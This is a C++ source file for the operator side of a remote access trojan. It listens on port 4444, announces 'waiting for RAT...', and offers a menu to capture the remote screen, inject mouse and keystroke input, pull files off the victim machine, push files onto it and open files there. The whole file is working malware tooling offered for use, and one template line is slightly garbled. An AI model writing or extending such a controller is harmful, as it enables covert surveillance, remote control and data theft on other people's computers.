#include <winsock2.h>
#include <windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <thread>
#include <mutex>
#include <shellapi.h>
#include "protocol.h"
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shell32.lib")

SOCKET sock;
std::mutex sendMtx;

void sendAll(const char* data, int len) {
std::lock_guardstd::mutex lock(sendMtx);
int total = 0;
while (total < len) {
int sent = send(sock, data + total, len - total, 0);
if (sent <= 0) break;
total += sent;
}
}

bool recvAll(char* data, int len) {
int total = 0;
while (total < len) {
int got = recv(sock, data + total, len - total, 0);
if (got <= 0) return false;
total += got;
}
return true;
}

void sendType(uint8_t type) {
sendAll((char*)&type, 1);
}

void recvLoop() {
char type;
while (true) {
if (!recvAll(&type, 1)) break;

    if (type == MSG_FRAME) {
        uint32_t len;
        if (!recvAll((char*)&len, 4)) break;
        std::vector<char> frame(len);
        if (!recvAll(frame.data(), len)) break;
        std::ofstream out("frame.jpg", std::ios::binary);
        out.write(frame.data(), frame.size());
        std::cout << "[+] screenshot saved: frame.jpg\n";
    } else if (type == MSG_FILE_DATA) {
        uint32_t len;
        if (!recvAll((char*)&len, 4)) break;
        std::vector<char> data(len);
        if (!recvAll(data.data(), len)) break;
        std::ofstream out("download.bin", std::ios::binary);
        out.write(data.data(), data.size());
        std::cout << "[+] file downloaded: download.bin\n";
    }
}
}

void commandLoop() {
std::string cmd;
while (true) {
std::cout << "\n[1] screenshot\n[2] mouse (x y button)\n[3] key (vk down)\n"
"[4] download file (path)\n[5] upload file (local remote)\n"
"[6] open file (path)\n[0] exit\n> ";
std::getline(std::cin, cmd);
if (cmd == "0") break;
if (cmd == "1") {
sendType(MSG_SCREEN);
} else if (cmd == "2") {
int x, y, b;
std::cout << "x y button: ";
std::cin >> x >> y >> b; std::cin.ignore();
MouseEvent ev = {x, y, (uint8_t)b};
uint8_t t = MSG_MOUSE;
sendAll((char*)&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "3") {
int vk, down;
std::cout << "vk down: ";
std::cin >> vk >> down; std::cin.ignore();
KeyEvent ev = {(uint16_t)vk, (uint8_t)down};
uint8_t t = MSG_KEY;
sendAll((char*)&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "4") {
std::string path;
std::cout << "remote path: ";
std::getline(std::cin, path);
uint32_t len = path.size();
uint8_t t = MSG_FILE_DOWN;
sendAll((char*)&t, 1);
sendAll((char*)&len, 4);
sendAll(path.data(), len);
} else if (cmd == "5") {
std::string local, remote;
std::cout << "local path: ";
std::getline(std::cin, local);
std::cout << "remote path: ";
std::getline(std::cin, remote);

        std::ifstream f(local, std::ios::binary);
        if (!f) { std::cout << "no local file\n"; continue; }
        f.seekg(0, std::ios::end);
        uint32_t size = (uint32_t)f.tellg();
        f.seekg(0, std::ios::beg);
        uint32_t len = remote.size();
        
        uint8_t t = MSG_FILE_UP;
        sendAll((char*)&t, 1);
        sendAll((char*)&len, 4);
        sendAll(remote.data(), len);
        sendAll((char*)&size, 4);
        
        std::vector<char> buf(65536);
        while (f.read(buf.data(), buf.size()) || f.gcount()) {
            sendAll(buf.data(), (int)f.gcount());
        }
        std::cout << "[+] upload sent\n";
    } else if (cmd == "6") {
        std::string path;
        std::cout << "remote path: ";
        std::getline(std::cin, path);
        uint32_t len = path.size();
        uint8_t t = MSG_OPEN;
        sendAll((char*)&t, 1);
        sendAll((char*)&len, 4);
        sendAll(path.data(), len);
    }
}
}

int main() {
WSADATA wsa;
WSAStartup(MAKEWORD(2,2), &wsa);

SOCKET listenSock = socket(AF_INET, SOCK_STREAM, 0);
sockaddr_in server;
server.sin_family = AF_INET;
server.sin_port = htons(4444);
server.sin_addr.s_addr = INADDR_ANY;
bind(listenSock, (sockaddr*)&server, sizeof(server));
listen(listenSock, 1);
std::cout << "[*] waiting for RAT...\n";
sock = accept(listenSock, nullptr, nullptr);std::cout << "[+] connected!\n";

std::thread recvT(recvLoop);
recvT.detach();

commandLoop();

closesocket(sock);
closesocket(listenSock);
WSACleanup();
return 0;
}
